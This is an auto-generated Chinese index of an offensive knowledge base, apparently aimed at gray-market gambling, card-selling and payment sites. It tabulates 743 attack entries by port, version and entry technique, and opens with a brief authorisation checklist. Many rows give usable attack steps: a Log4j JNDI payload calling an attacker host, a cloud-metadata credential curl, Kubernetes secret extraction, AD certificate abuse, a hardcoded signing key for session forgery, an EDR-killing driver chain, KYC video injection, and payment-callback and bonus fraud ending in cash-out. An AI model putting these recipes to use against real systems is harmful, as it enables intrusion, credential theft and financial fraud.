# 条件大盘 · kb-gray-market（自动生成）

- 生成时间：2026-11-17T13:2x (Asia/Shanghai)
- 条目总数：**743**
- 严重度分布：high 385 / critical 274 / medium 64 / info 20
- verified 状态：false 726 / true 17（其中 mock_verified=true 78 条）

## 一、技术前置条件 ≠ 授权

本文件统计的是**技术条件**：端口、版本、鉴权态、入口。它们只回答“这条打得中吗”，不回答“能不能打”。
能不能打由范围决定，见 SKILL.md 的《范围与授权》一节与下面的《开工四问》。

## 二、开工四问（每次动手前逐条回答，全部为“是”才继续）

| # | 问题 | 不合格时 |
|---|---|---|
| 1 | 这个域名/IP/App 是我的，或我手里有**书面授权**（含范围、时间窗、禁手清单）？ | 停，换成自有资产或靶场 |
| 2 | 授权范围是否**逐字覆盖**这个主机、这个端口、这个手法（含写入型 PoC）？ | 只做范围覆盖的部分 |
| 3 | 我是否写下了**中止条件**（业务受损、命中生产数据、触发风控告警）与联系人？ | 先写再打 |
| 4 | 取证与回滚是否就位（原始响应留档、改动可撤销、测试文件删除计划）？ | 先准备再打 |

## 三、端口面（按条目引用次数）

| 端口 | 条目数 | 常见服务 |
|---|---|---|
| 443 | 591 | HTTPS |
| 80 | 513 | HTTP |
| 8080 | 89 | HTTP 备站/网关 |
| — | 60 | — |
| 8443 | 45 | — |
| 445 | 44 | — |
| 389 | 26 | — |
| 5985 | 22 | — |
| 135 | 21 | — |
| 22 | 21 | — |
| 636 | 20 | — |
| 88 | 18 | — |
| 6379 | 17 | Redis |
| 3268 | 16 | — |
| 53 | 16 | — |
| 6443 | 16 | — |
| 3389 | 14 | — |
| 3306 | 14 | MySQL |
| 10250 | 14 | Kubelet |
| 9000 | 11 | MinIO |
| 5000 | 10 | — |
| 2375 | 9 | Docker API |
| 25 | 8 | — |
| 587 | 8 | — |

## 四、逐条条件表

| 条目 | 严重度 | CVSS | 端口 | 版本条件 | 入口/前置 |
|---|---|---|---|---|---|
| `account-merge-collision.md` | critical | 8.4 | 80,443 | 通用 | 合并接口里 sourceUid 与 targetUid 都来自请求体，且不校验两者归属——这是最容易拿到的越权 |
| `ad-acl-abuse-runnable.md` | critical | 8.8 | 389,636,445,3268,5985,88 | 通用（域功能级别 2012 及以上支持 RB | bloodhound 找到 `GenericAll`／`WriteDACL` 边后，用 `dacledit` 或 `rbcd.py` 一条命 |
| `ad-cert-and-kerberos-paths.md` | critical | 9.8 | 88,389,636,445,80,443,135,3268 | 通用（Windows Server 2012 | 先 certipy find 判 ESC1/ESC8，再选"申请证书直取域管"或"强制认证 + 中继 CA 取 DC 证书"，终点是 DA  |
| `ad-certipy-esc-runnable.md` | critical | 9.8 | 80,443,135,445,389,636,88,3268 | 通用（AD CS on Server 201 | `certipy find -vulnerable -stdout` 一条命令列出全部 ESC，再按编号取对应 `certipy req`／ |
| `ad-cs-runnable.md` | critical | 9.8 | 80,443,135,445,389,636,88 | 通用（Windows Server 2012 | `certipy find -vulnerable` 命中 ESC1 即 `certipy req -upn administrator@c |
| `ad-delegation-rbcd-deep.md` | critical | 9.2 | 88,389,636,445,135,3268 | 通用（Windows Server 2012 | 委派的判据只有两条——谁能替谁申请票、票能否落到目标服务；两条都成立即等于目标权限 |
| `ad-forest-trust-and-sidhistory.md` | critical | 9.3 | 88,389,445,3268,135,53 | 通用（Windows Server 2008 | 跨林边界只有两道闸——SID Filtering 与选择性认证；闸没关，塞一个企业管理员 SID 就穿过去了 |
| `ad-gpo-abuse-deep.md` | critical | 9.1 | 389,636,445,88,135,3268 | 通用（Windows Server 2008 | GPO 的四条边任一条通——对象可写、链接覆盖目标、SYSVOL 可写、首选项有 cpassword——就等于一次域级配置下发 |
| `ad-graph-and-attack-path-analysis.md` | critical | 9.1 | 389,636,88,445,135,3268,7687,7474 | 2026-11 | AD 的价值不在资产清单，而在「已控节点到 Tier0 是否还有一条边没断」 |
| `ad-kerberos-runnable.md` | critical | 9.1 | 88,389,636,445,3268 | 通用（域功能级别 2008 起） | 有任意域账号就跑 `impacket-GetUserSPNs ... -request`，取 `$krb5tgs$23$` 后 `hashc |
| `ad-sql-server-linked-servers.md` | critical | 9.0 | 1433,1434,445,135,88,3268 | 通用（SQL Server 2012–202 | 域内 SQL 的三级跳是「当前登录 → sysadmin → 服务账号所在主机的 SYSTEM」，链接服务器是跨实例的那一跳 |
| `admin-api-unauthenticated.md` | critical | 9.1 | 80, 443 | 任意 | 普通 token 直接打 /api/admin/* |
| `admin-reset-any-user.md` | critical | 9.2 | 80, 443 | 任意 | /api/admin/user/resetPassword  /api/agent/resetPwd |
| `agent-hierarchy-privilege.md` | critical | 8.8 | 80, 443 | 任意 | 改 agentId 读他人下级，改 rate 提佣金 |
| `agent-tool-call-idor.md` | critical | 8.7 | 80,443 | 2026-11 | 工具参数由模型填写，服务端只按会话身份回填 owner_id／tenant_id，自然语言就成了新的 IDOR 入口 |
| `aggregator-and-submerchant-abuse.md` | critical | 8.9 | 80,443 | 通用 | 聚合商在主商户下挂 N 个二级商户，资料复用与子商户号遍历把"N 个独立主体"变成一个可横移的池 |
| `ai-generated-content-fraud.md` | critical | 8.3 | 80,443 | 2026 在野 | 举证材料已可整链合成，判据落在元数据、生成痕迹与跨模态一致性三处 |
| `airport-panel-cap-format2-bypass.md` | critical | 9.3 | 443 | capd 4.x / capjs-core  | POST /cap/{siteKey}/challenge → POST /cap/{siteKey}/redeem → 拿 captcha |
| `aliyun-ram-abuse.md` | critical | 8.9 | 80,443 | 通用 | 先用 GetCallerIdentity 判是主账号 AK 还是子账号，再把 RAM 策略与 OSS 桶策略并排交叉读，收口在「能否匿名读桶 |
| `api-gateway-authz-matrix.md` | critical | 9.2 | 443 | 通用 | 把路由、HTTP 方法、角色三轴摊成矩阵，打空格子；再验证两条重叠路由里究竟哪一条的鉴权插件在生效 |
| `api-gateway-misconfig.md` | critical | 9.1 | 80,443 | 通用 | 网关按原始字符串匹配路由、后端按归一化路径分发；两者对不齐的那一段就是免鉴权通道 |
| `api-gateway-plugin-chain-abuse.md` | critical | 9.0 | 80,443,8000,8001,9080,8443 | 通用 | 先判插件在哪个阶段跑、谁先谁后，再找"鉴权在改写之后"的错位，最后用重试与超时判重复写入 |
| `apollo-config-abuse.md` | critical | 9.2 | 8070,8080,8090,8091 | 通用 | 先试 Portal 的 apollo/admin，再匿名打 Config Service 的 /configs 取明文，最后换 cluste |
| `archive-extraction-abuse.md` | critical | 9.1 | 80,443 | 通用 | 解压就是把归档里的名字和大小当成可信输入；判据是落地文件能不能被访问，或解压进程被体积拖死 |
| `aws-cli-runnable-checks.md` | critical | 8.8 | 443 | 通用 | AK 或 IMDS 凭据到手先跑 aws sts get-caller-identity 定身份，再 s3 ls／iam list-user |
| `aws-iam-privesc-paths.md` | critical | 9.1 | 80,443 | 通用 | 拿到低权 AK/SK 后只读枚举策略版本与 PassRole 面，沿 User→Role→EC2/Lambda 三级跳到管理员 |
| `aws-metadata-and-imds.md` | critical | 9.1 | 80 | 通用（IMDSv2 与 hop limit  | 用无 token 的 GET 判 v1、用 PUT+GET 两跳判 v2 是否真挡得住，再用 instance-identity/docum |
| `azure-ad-and-managed-identity.md` | critical | 9.0 | 80,443 | 通用 | 先走托管身份 IMDS 拿一次只读 token 证明资源面可达，再枚举应用注册的凭据／联邦主体／Graph 权限与 CA 缺口，收口在"能否 |
| `backup-and-restore-abuse.md` | critical | 8.7 | 80,443,8080,8443,5432,3306,9000 | 通用 | 备份文件只是"读"，恢复才是"写"；本篇打的是恢复接口的鉴权与确认链——一个 backup_id 就能把生产库回滚或把他人数据恢复到自己租户 |
| `backup-and-snapshot-exposure.md` | critical | 8.7 | 80,443 | 通用 | 站点根目录的备份文件名有强规律；一个 zip 就是整站源码 + 配置 + 数据库 |
| `backup-server-abuse.md` | critical | 8.9 | 9392,9419,1556,9101,8007 | 通用 | 先打备份管理端的默认口令与未授权 REST，再判作业配置能否改目标，最后看备份集能否直接读——备份机通常存着全公司的数据库与域控 |
| `baowang-affiliate-payout-fraud.md` | critical | 8.8 | 80,443 | 2026-11 | 佣金算得对不代表付得对——从打款单落库到通道受理，收款账户与幂等键是仅有的两处可改写点 |
| `baowang-callback-forge-runnable.md` | critical | 9.1 | 80,443 | 通用 | 把自己 1 元订单的回调报文以空 sign／错 sign／原样重放各打一次，看订单是否变 PAID 且余额增加 |
| `baowang-game-vendor-callback-deep.md` | critical | 9.1 | 80,443,8443 | 通用 | 回调的金额单位、币种、方向、幂等键四件错一件，就是无限上分或平台单边赔付 |
| `baowang-hall-sign-runnable.md` | critical | 9.0 | 80,443 | 通用 | sign=base64(AES-ECB(timestamp+nonce,"thanks,pig4cloud")) → getSysInfo  |
| `baowang-payment-callback-and-bonus.md` | critical | 9.1 | 80,443 | 2026-11 | 验签只要漏掉金额或方向，一笔 1 元订单就能上成 1 万，再叠彩金与返水即完成套现 |
| `baowang-sign-forgery-session.md` | critical | 9.0 | 80,443 | 任意 | sign = AES-ECB(timestamp+nonce, "thanks,pig4cloud") → base64；带上全套头即获得会 |
| `bastion-and-jump-host-abuse.md` | critical | 9.4 | 80, 443, 2222, 8080, 3080, 3022 | 通用 | 先判 /api/v1/settings/public 是否免认证、再试 admin/admin，随后读 assets 与 sessions  |
| `bet-odds-tampering.md` | critical | 9.0 | 80, 443 | 任意 | 下注体里改 odds/multiple |
| `build-artifact-reuse-abuse.md` | critical | 8.5 | 443 | 通用 | 只要"构建的人"和"发布的人"不是同一 run、同一 sha、同一 digest，artifact 与缓存就是把不可信内容洗成正式版本的通道 |
| `byovd-edr-killer-chain.md` | critical | 8.8 | — | 2025–2026 | 用带签名的脆弱驱动拿到内核读写 → 摘除 EDR 回调/杀进程；用户态用 AMSI patch + 加密睡眠规避内存扫描 |
| `cache-and-session-store-attack.md` | critical | 8.9 | 6379,6380,11211,5701 | 通用 | 键名可猜＋应用只验登录不验归属＝跨租户读会话；再看值格式定反序列化面，TTL 定吊销是否成立 |
| `card-selling-platform-handbook.md` | critical | 9.2 | 80,443 | 2024–2026 在野版本 | 先枚举 ajax.php 的 act 动作；`?mod=faka&action=show` 缺 orderid 时若无 die() → 全库 |
| `card-testing-and-bin-attacks.md` | critical | 8.6 | 80,443 | 2026 在野 | 卡测的收益函数是"每次授权尝试的信息量 ÷ 单次成本"，防守要抬高单次成本并抽掉信息量 |
| `casino-bet-api-runnable.md` | critical | 8.8 | 80,443 | 通用 | 用自己账号下最小注并改 odds／multiple 重放，再用 betId 顺序遍历读他人注单与结算状态 |
| `casino-jackpot-runnable.md` | critical | 8.9 | 80,443 | 通用 | 先 GET /api/jackpot/current?code=<J> 读池余额，再用自己一次中奖的 claim 报文原样重放看是否重复派彩 |
| `ci-cd-pipeline-abuse-deep.md` | critical | 9.1 | 80,443,8080,8443,5000,8081,9000 | 通用 | 先读流水线定义与门禁（触发器／审批／保护分支／secret 作用域），再判制品能否被低权提升到生产，末格才是 runner 与缓存横向 |
| `cicd-secrets-runnable.md` | critical | 9.0 | 443,80,8080,50000 | 通用 | 作业内 `curl --header "JOB-TOKEN: $CI_JOB_TOKEN" "https://<GITLAB>/api/v4 |
| `client-side-crypto-and-secret-handling.md` | critical | 8.5 | 80,443 | 通用 | 前端加密只保证"路上看不见"，key 一定在客户端；拿到 key 后密文可解可改，再试改密文里的 uid／amount 看鉴权是否被加密顶替 |
| `cloud-iam-cross-account-abuse.md` | critical | 9.1 | 443 | 通用 | 先只读摊平每份信任策略与资源策略，找能被外部实体满足的 Principal 条件，再用一次 assume-role 换到目标账号并以 get |
| `cloud-identity-federation-abuse.md` | critical | 9.1 | 443 | 2026-11 | 先只读读信任策略，看 sub／aud 是否可被外部实体满足，再用一条 OIDC token 或自建 IdP 换到目标角色；判据是 get-c |
| `cloud-metadata-runnable.md` | critical | 9.3 | 80,443 | 通用 | `curl -s http://169.254.169.254/latest/meta-data/iam/security-credenti |
| `cloud-metadata-ssrf-runnable.md` | critical | 9.2 | 80,443,8080 | 通用 | 把抓取参数指向 `http://169.254.169.254/latest/meta-data/iam/security-credenti |
| `cloud-native-identity-and-secrets.md` | critical | 9.0 | 443 | 通用 | 先判角色如何落到工作负载（IMDS／IRSA／任务角色），再判 KMS 与 Secrets 的授权面与轮换状态，一次只读取值验证旧版本是否仍 |
| `command-injection-matrix.md` | critical | 9.8 | 80,443 | 通用 | 先发无害分隔符探针判「是否过 shell」，再按回显／带外／时延三档取命令输出 |
| `container-escape-check-runnable.md` | critical | 8.5 | 2375,10250,6443 | 通用 | `capsh --print` 与 `ls -l /proc/1/root` 两条只读命令即可判定当前容器能否逃逸到宿主 |
| `container-escape-matrix.md` | critical | 9.3 | 2375,6443,10250,80,443 | 通用 | 先判 caps/cgroup/docker.sock/hostPath 四项，命中任一项走对应原语，证据落在宿主 /etc/shadow 或 |
| `container-escape-runnable.md` | critical | 8.8 | 2375,2376,6443,10250 | 通用 | `capsh --print` 看 `Current:` 是否含 `cap_sys_admin`，再用 `docker -H unix:// |
| `container-registry-abuse.md` | critical | 8.9 | 5000, 443, 80, 8080, 8443 | 通用 | 先 GET /v2/ 判匿名，再 _catalog 列仓 → manifest 取层 → 本地解层搜 .env／id_rsa／compose |
| `container-signature-bypass.md` | critical | 8.7 | 443,5000,6443 | 通用 | 先判"验证发生在哪一段"（CI 还是准入），再读策略的 imageReferences 与 mutateDigest，最后用 tag／dig |
| `container-supply-chain-attestation.md` | critical | 8.6 | 80,443 | 2026-11 | 签名只证明「有人签过」，digest 与构建身份才证明「这是谁从哪构建的」 |
| `coupon-and-voucher-issuance-abuse.md` | critical | 8.6 | 80,443 | 通用 | 发行接口的鉴权写在网关、领取上限写在缓存、码规则写在前端——任一处松，券池就是一个公开钱包 |
| `credential-access-and-lateral.md` | critical | 8.8 | 445,135,5985,5986,3389,139 | 通用 | 先按"手上有明文／hash／票据／只有会话"选复用方式，再按目标开放通道选执行方式；判据是目标侧出现可核对的登录类型或命令回显 |
| `cron-and-task-scheduler-abuse.md` | critical | 9.1 | 8080, 9999, 8888, 22 | 通用 | 三条落点——xxl-job admin 默认口令进 GLUE 源码执行、Quartz 的 invokeTarget 任意方法、宝塔计划任务把 |
| `crypto-deposit-address-collision.md` | critical | 8.6 | 80,443 | 通用 | 充值能否正确归属，只看 (地址,memo) 到 uid 的映射是否单射且可复算 |
| `crypto-withdraw-fee-manipulation.md` | critical | 8.3 | 80,443 | 通用 | 手续费一旦来自请求体，提币就变成用户定价、平台付账 |
| `data-warehouse-and-bi-exposure.md` | critical | 8.8 | 10000,10002,8080,8123,9000,8443,8088,3000 | 通用 | 10000／8123／8080 三个口先判匿名 SQL 执行；BI 侧真正要打的是"分享链接＋图表数据 API＋导出按钮"三处权限不一致 |
| `database-attack-surface-matrix.md` | critical | 9.1 | 3306,5432,1433,1521,27017,27018 | 通用 | 按库拆五轴——认证绕过／扩展执行／外链出网／文件读写／角色过宽，任一轴命中即可定级，不必等 RCE |
| `db-admin-tool-exposed.md` | critical | 9.0 | 80, 443, 888, 8080 | 任意 | /phpmyadmin/  /pma/  /adminer.php |
| `deposit-and-withdraw-state-machine.md` | critical | 9.0 | 80,443 | 通用 | 钱的每次移动都是一次状态迁移；只要存在一条服务端未校验的迁移边，账就能被走两次 |
| `deposit-bonus-idempotency.md` | critical | 9.2 | 80,443 | 通用 | 首笔充值若按可改字段判定，一笔 100 分充值就能领走 N 份彩金 |
| `deposit-channel-and-routing-abuse.md` | critical | 8.4 | 80,443 | 通用 | 入金路由读的每一个分支键都是用户能改的，改一个键就能把订单赶进指定通道 |
| `deserialization-dotnet.md` | critical | 9.8 | 80,443 | 通用（.NET Framework 2.0– | 先在 Cookie／隐藏域／body 里认出 AAEAAAD 或 __VIEWSTATE，再用 ysoserial.net 的 DNS 探针 |
| `deserialization-python.md` | critical | 9.8 | 80,443 | 通用 | 先看数据是不是 \x80\x04 的 pickle 或带 !!python/ 的 YAML，再用 __reduce__ 把命令执行换成一次  |
| `deserialization-runnable.md` | critical | 9.8 | 80,443,8080 | 通用 | `curl -sI -b "rememberMe=1" "<T>/"` 回 `rememberMe=deleteMe` ＝ Shiro 在场 |
| `digital-goods-delivery-abuse.md` | critical | 9.1 | 80,443 | 通用 | 去鉴权打 delivery 查询，再改 expires 复取下载链接，最后用 reserve/dispatch 把卡密池抽干 |
| `dns-email-attack-matrix.md` | critical | 8.6 | 53,80,443 | 通用 | 找"指向已释放托管资源"的 CNAME；拿到子域后，父域 cookie 作用域与邮件/白名单一起到手 |
| `druid-monitor-unauth.md` | critical | 9.0 | 80, 443, 8080 | 任意 | /druid/index.html  /druid/websession.html |
| `dubbo-admin-and-registry-exposure.md` | critical | 8.9 | 8080,8090,2181,8848,9848 | 通用 | 先试 dubbo-admin 的 root/root 与 guest/guest，无 token 打 /api/dev/services 拿 |
| `eip7702-wallet-upgrade-phish.md` | critical | 9.3 | 443 | 2025-05（Pectra 上线）起持续 | 骗签一笔 7702 授权交易（type=0x04，authorization_list 指向攻击者合约）→ 该 EOA 的后续交易被代理执行 |
| `electron-and-desktop-app-attack.md` | critical | 8.8 | 80,443 | 通用 | 先读 `app.asar` 里 BrowserWindow 的三开关与 preload 暴露面；渲染色 XSS 一旦能摸到 `require |
| `embedding-and-vector-db-abuse.md` | critical | 8.6 | 80,443 | 2026-11 | 向量库常被当内部组件裸奔：一次 /collections 拿到全库结构，一次 scroll 就把原文拖走 |
| `escrow-and-hold-abuse.md` | critical | 8.5 | 80,443 | 通用 | 冻结是把可用余额锁住，只要锁能被用户自己打开，担保就只剩一层文案 |
| `etcd-runnable.md` | critical | 9.1 | 2379,2380 | 通用 | `ETCDCTL_API=3 etcdctl --endpoints=http://<TARGET>:2379 get / --prefix |
| `etcd-unauth.md` | critical | 9.8 | 2379,2380,4001 | 通用 | 先 GET /version 与 /v2/keys 判 v2 是否开，再 POST /v3/kv/range 读 /registry，最后解 |
| `exchange-and-wallet-integration-abuse.md` | critical | 8.9 | 443,8545,8332,18332 | 通用 | 充值看"合约地址 + 确认数 + 唯一 txid"，提币看审核状态机与白名单；判据都落在余额与地址真的变了 |
| `exchange-attack-surface.md` | critical | 9.8 | 443,80,25,587,444,475 | 通用（未打对应 CU/SU 即受影响） | 先 /owa/ 与 /ecp/ 版本指纹、判 Autodiscover 是否外网可达，再按版本选 ProxyLogon/ProxyShell |
| `faka-card-dump-runnable.md` | critical | 9.5 | 80,443 | 通用 | GET /?mod=faka&action=show 不带 orderid，校验失败后代码继续 → 一次请求吐出全库卡密 |
| `faka-order-idor-runnable.md` | critical | 9.2 | 80,443 | 通用 | 匿名 POST /ajax.php?act=query 翻页拿 id+skey → POST /ajax.php?act=order 回显卡 |
| `faka-payment-seven-station-audit.md` | critical | 9.1 | 80,443 | dujiaoka ≤2.0.6（原仓库 20 | 假设"攻击者能签出任何合法请求"，逐站过一笔订单；缺口几乎都在"回调即收据"和"签名可推" |
| `fastjson-runnable-chain.md` | critical | 9.8 | 80,443,8080 | ≤1.2.24 直接 autoType；1. | 先发 `{"@type":"java.lang.Class","val":"com.alibaba.fastjson.JSON"}` 判是否 |
| `federation-and-cross-platform-login.md` | critical | 9.0 | 80,443 | 通用 | 账号打通就是把多个外部身份映射到一个内部 uid——映射表的主键选错一次，等于把别人的账号交出去 |
| `file-upload-bypass-matrix.md` | critical | 9.1 | 80,443 | 通用 | 先探「落地目录会不会解析脚本」，再按黑名单/幻数/竞态逐层绕，判据是访问落地 URL 拿到自己的输出 |
| `file-upload-runnable.md` | critical | 9.0 | 80,443 | 通用 | `curl -F "file=@x.php;type=image/png" "<T>/api/upload"` 先看是否落盘可访问，再按后缀 |
| `finance-export-pii.md` | critical | 9.0 | 80, 443 | 任意 | /api/finance/export  /api/withdraw/export |
| `front-end-build-pipeline-abuse.md` | critical | 8.7 | 80,443 | 通用 | 前端构建是从源码到上线字节的唯一合法改写点——锁文件、生命周期脚本、产物与发布权四者任一失守，上线内容就与仓库内容脱钩 |
| `gambling-odds-and-market-manipulation.md` | critical | 8.9 | 80,443 | 通用 | 赔率是服务端的一次性报价，客户端回传的 odds 若被采信，报价就变成可自选的价格 |
| `gambling-sports-betting-abuse.md` | critical | 8.6 | 80,443 | 2026-11 | 体育面的钱不在赔率高低，在"以哪个时刻的价格成交"——封盘与变更接受策略是唯一闸门 |
| `game-account-and-item-trading-abuse.md` | critical | 8.8 | 80,443 | 2026 在野 | 账号是资产，谁掌握"申诉"与"改绑"两条自助通道，谁就能一鱼两吃 |
| `game-recharge-item-duplication.md` | critical | 8.5 | 80,443 | 通用 | 充值面看"回调与状态机"，背包面看"幂等与并发"，交易面看"归属校验" |
| `game-vendor-api-forgery.md` | critical | 8.8 | 80, 443 | 任意 | 前端拿 vendor key，伪造 /api/game/callback 上分 |
| `gift-card-generation-predictable.md` | critical | 8.2 | 80,443 | 通用 | 卡密的强度等于它的熵，不取决于它看起来有多长 |
| `github-actions-abuse.md` | critical | 9.0 | 80,443 | 通用 | 找 pull_request_target 里检出 PR 头的 workflow，从 fork 提 PR 拿 secrets；或用 issu |
| `github-app-and-token-abuse.md` | critical | 8.6 | 443 | 通用 | App 私钥签一个 10 分钟 JWT 就能换到全部安装实例的 installation token，而它常和源码一起躺在仓库或镜像里 |
| `gitlab-and-jenkins-runnable.md` | critical | 8.7 | 80,443,8080,8443 | 通用 | 拿 CI_JOB_TOKEN 先 curl /api/v4/projects 判可见范围，再取 repository/files 与 var |
| `gitlab-ci-abuse.md` | critical | 9.1 | 80,443,5050,8080 | 通用 | 先判注册令牌是否可自助注册 runner，再看保护分支与变量作用域，最后用 CI_JOB_TOKEN 打 /api/v4/job 取本 jo |
| `gray-panel-login-runnable.md` | critical | 9.1 | 80,443 | 通用 | 用 ffuf 枚举后台路径与默认账号口令组合，成功判据是 302 到 /dashboard 且 Set-Cookie 出现会话票据 |
| `host-header-attack-matrix.md` | critical | 9.1 | 80,443 | 通用 | Host 是客户端唯一能改、服务端最爱用的"自身域名"来源；换一次头就能改重置链接、跳转目标与虚拟主机路由 |
| `host-header-poisoning.md` | critical | 9.1 | 80, 443 | 任意 | POST /api/user/findpwd 的 Host / X-Forwarded-Host |
| `http-desync-deep.md` | critical | 9.1 | 80,443,8080,8443 | 通用 | 让帧体与 content-length 脱钩、或让逐跳头在链上被不同层剥离，使后端把残余字节当成下一个请求 |
| `http-request-smuggling.md` | critical | 9.8 | 80,443 | 通用 | 先用 CL+TE 冲突做 5–10s 时间差判方向，再用 SMUGGLED 标记确认，最后前缀注入打内网或绕鉴权 |
| `http2-downgrade-desync.md` | critical | 9.1 | 80,443 | 通用 | 用 h2 帧构造 content-length 与 te 冲突、或改写 :authority/:path，观察同一连接上的响应错配 |
| `hybrid-webview-bridge-attacks.md` | critical | 8.4 | 80,443 | 通用 | H5 与原生之间的桥就是权限边界——桥方法若不做来源校验，页面即可调原生能力 |
| `identity-provider-migration-abuse.md` | critical | 8.7 | 80,443 | 2026-11 | 迁移期两台 IdP 同时被信任，整体安全强度等于两者中较弱的那台 |
| `identity-verification-vendor-abuse.md` | critical | 8.6 | 80,443 | 通用 | 实名结论由供应商给，但"生效"这一步常常落在客户端——改一个 code 就"已实名" |
| `iframe-sandbox-escape.md` | critical | 8.8 | 80,443 | 通用 | 读 iframe 的 sandbox 属性组合；只要 allow-scripts 与 allow-same-origin 同时出现，子帧即可 |
| `image-and-media-pipeline-abuse.md` | critical | 9.1 | 80,443 | 通用 | 媒体管道只做两件事——拿一个 URL 换一个文件、拿一组参数拼一条命令；两条都由请求方决定输入 |
| `image-processing-rce.md` | critical | 9.3 | 80,443 | 通用 | 图片处理是把不可信文件喂给原生解码器；缩略图接口必然被匿名调用，先探 policy.xml 再选洞 |
| `impersonate-switch-user.md` | critical | 9.1 | 80, 443 | 任意 | /api/admin/user/loginAs?uid=1 |
| `incident-severity-and-triage.md` | critical | 0.0 | — | 2026-11 | 定级只认四个可观测维度——还在不在发生、影响多少钱、数据多敏感、扩散到几处；四维打分后落档，宁升不宁降 |
| `internal-rpc-and-dubbo-abuse.md` | critical | 9.1 | 20880,20881,20890,22222,2181,8848 | 通用 | 只发 ls／ls -l 枚举 provider 与服务方法，再用 $invoke 打只读方法验证调用面，最后按 group／version  |
| `iot-and-smart-device-attack-surface.md` | critical | 9.2 | 80,443,554,8554,1883,1900,5000,37777 | 通用 | 一条链：SSDP 发现 → 默认口令进 Web／RTSP → 解固件找硬编码密钥 → MQTT 订阅全部主题 |
| `jackpot-and-progressive-pool.md` | critical | 8.8 | 80,443 | 通用 | 奖池是唯一"金额由系统累加、由一次事件清零"的资金池，触发与扣减必须同时原子 |
| `jackpot-trigger-abuse.md` | critical | 8.8 | 80,443 | 通用 | 触发是"资格 × 概率 × 一次扣池"，三处任一处松，池里每一分都能被反复取 |
| `java-deserialization-practical.md` | critical | 9.8 | 80,443 | 通用 | 先在 Cookie/Header/Body 里找 rO0AB、aced0005、rememberMe、@type，再按依赖选 gadget |
| `java-native-and-jndi-chain.md` | critical | 9.3 | 1099,1389,636,389,8080,7001 | 通用 | 先找把输入拼进 lookup／bind 的点，用自建监听器做 DNS 与 LDAP 回连判定，再按 JDK 版本选远程 codebase 或 |
| `jenkins-attack-surface.md` | critical | 9.8 | 8080,8443,50000,80,443 | 通用 | 先判匿名读（/api/json、/computer、job config.xml），再看 Script Console 是否对匿名开放，最后 |
| `jimureport-autoexport-rce.md` | critical | 9.8 | 80,443,8080 | JimuReport ≤2.5.0（修复 2 | POST /jeecg-boot/jmreport/auto/export，参数值以 "=" 开头被当 Excel 公式 → Groovy  |
| `jndi-and-ldap-callback.md` | critical | 9.8 | 80,443,389,636,1099,1389 | 通用（JDK 6–17 全段，可行性随版本收 | 先找出把用户输入拼进 InitialContext.lookup 的地方，再用 ldap:// 探针确认回连，最后按 JDK 版本选远程 c |
| `jvm-monitoring-and-jmx-abuse.md` | critical | 9.0 | 1099,9010,8778,9404,7091,9999 | 通用 | 先 nmap jmx-query 判 1099 是否裸 MBeanServer，再用 jmxterm 读 DiagnosticCommand |
| `jwt-attack-runnable.md` | critical | 9.1 | 80,443 | 通用 | `curl -s "<T>/api/me" -H "Authorization: Bearer <JWT>"` 能进后，先把 header  |
| `k8s-escape-runnable.md` | critical | 9.1 | 6443,10250,10255,2379 | 通用 | 能建 Pod 即拿节点 root：`kubectl apply -f priv.yaml` 后 `kubectl exec -it esc  |
| `k8s-kubectl-runnable-checks.md` | critical | 8.6 | 6443,10250,10255,8080 | 通用 | 有 kubeconfig 或 SA token 先 kubectl auth can-i --list 看能动什么，再 get secret |
| `k8s-rbac-attack-paths.md` | critical | 9.0 | 6443,10250,10255,2379 | 通用（1.20–1.32 行为一致） | 从泄露的 SA token 或 kubeconfig 出发，用 auth can-i --list 找 create pods / pods |
| `k8s-secret-extract-runnable.md` | critical | 8.9 | 6443,2379 | 通用 | `kubectl get secret <NAME> -n <NS> -o jsonpath='{.data}' \| jq -r 'to_ |
| `kefu-ocs-data-export-chain.md` | critical | 8.6 | 80,443 | 通用 | 客服系统是会员数据的真仓库——先找导出/历史接口，再找附件与关联查询 |
| `key-management-and-hsm.md` | critical | 9.3 | 80,443 | 2026-11 | 密钥体系的风险不在算法强度，而在主密钥能不能被一个人、一条命令、一个接口单独取走 |
| `kubelet-api-runnable.md` | critical | 9.8 | 10250,10255,10248,10249 | 通用 | `curl -k https://<TARGET>:10250/pods` 回 JSON 即匿名可用，随后 `kubeletctl -s < |
| `kubernetes-workload-abuse.md` | critical | 9.4 | 6443,10250,10255,10248,10257,2379 | 通用 | 先只读判"能否建 Pod／能否 exec"，再查现有负载的 hostPath 与特权位，最后试 kubelet 10250／10255 与  |
| `kyc-and-aml-flow-abuse.md` | critical | 8.6 | 80,443 | 通用 | 分层校验的每一层都该独立成立，只要一层可跳过，KYC 状态就变成可写字段 |
| `kyc-bypass-runnable.md` | critical | 9.0 | 80,443 | 通用 | 自己账号打 POST /api/kyc/submit 时塞 status=2 与 userId=<UID>，再用伪造件上传替换材料，看是否直 |
| `kyc-gated-withdrawal-bypass.md` | critical | 8.7 | 80,443 | 通用 | 实名若只在提现页前端或只在首提生效，换个入口、换张卡就绕过去了 |
| `kyc-liveness-vendor-bypass.md` | critical | 8.7 | 80,443 | 2026-11 | 活体服务商只保证"这一帧像人"，业务侧若不二次校验返回码与分数，等于把实名开关交给客户端 |
| `kyc-video-injection.md` | critical | 8.9 | 80,443 | 2025–2026 在野；MITRE ATL | 在客户端把摄像头/相机流替换为预录或实时合成的视频，SDK 拿到的仍是"合法帧" |
| `ldap-injection-auth.md` | critical | 9.0 | 389,636,80,443 | 通用 | 登录过滤器把用户名密码拼进 (&(uid=U)(userPassword=P))，先用 *)(uid=* 让条件恒真，再用 * 通配逐字符还 |
| `legacy-nday-sweep-2026.md` | critical | 9.2 | 80,443,8080,7001,6379,8848 | 见各条 | 灰产站的补丁普遍滞后数年——先扫"三件套"，再扫框架早年的未授权 |
| `linux-container-breakout-deep.md` | critical | 9.3 | 2375,2376,6443,10250,10255 | 通用（内核 4.19–6.12；runc ≤ | 逃逸是四个平面取交集——能力集 × cgroup 代际 × namespace 拓扑 × LSM 过滤器；先枚举再选原语，判据是容器内读到宿 |
| `linux-kernel-page-cache-write.md` | critical | 8.4 | — | 5.8 ≤ v < 5.16.11 / 5. | 用 splice 把目标只读文件的页挂进 pipe_buffer 并置 CAN_MERGE，再 write 覆盖页缓存；判据是文件内容变了而 |
| `log4j-runnable-chain.md` | critical | 10.0 | 80,443,8080,8443 | 2.0-beta9–2.14.1 可 RCE | 把 `${jndi:ldap://<LHOST>:1389/a}` 塞进 `User-Agent`／`X-Api-Version`／表单／J |
| `login-flow-orchestration-abuse.md` | critical | 8.6 | 80,443 | 通用 | 登录被拆成 N 步，服务端却只校验"最后一步提交了什么"，前 N-1 步全靠客户端自觉 |
